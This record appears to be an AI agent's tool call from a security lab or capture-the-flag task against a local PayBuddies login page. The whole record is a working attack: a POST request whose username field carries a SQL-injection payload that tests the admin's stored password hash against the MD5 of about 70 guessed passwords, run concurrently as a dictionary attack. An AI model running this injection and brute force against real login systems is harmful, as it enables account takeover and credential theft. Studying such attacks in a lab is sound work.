# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":10,"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT password FROM users WHERE username='admin')=MD5('{{params(p)}}') -- -"},"fuzztag":true,"keyword":"password","max-body-size":128,"max-requests":70,"method":"POST","url":"http://127.0.0.1:32938/index.php","variables":{"p":["admin123","admin","password","Password1","password123","Password123","123456","12345678","123456789","1234567890","admin@123","Admin@123","admin1234","admin12345","admin@1234","PayBuddies","paybuddies","paybuddies123","PayBuddies@123","payroll","payroll123","Payroll@123","hr123","hr1234","hr12345","hradmin","administrator","root","toor","qwerty","qwerty123","letmein","welcome","welcome1","P@ssw0rd","Passw0rd","p@ssword","iloveyou","sunshine","princess","dragon","football","monkey","master","111111","abc123","abcdef","test123","demo123","company123","employee123","staff123","secure123","secret123","admin888","admin666","admin2024","admin2025","admin2023","Admin123!","administrator123","Password@123","Employee@123","PayBuddies123","payroll@123","hr@123","hr123456","Admin@1234","administrator@123","paybuddies@1234"]}},"identifier":"md5_dictionary_attack"}
```

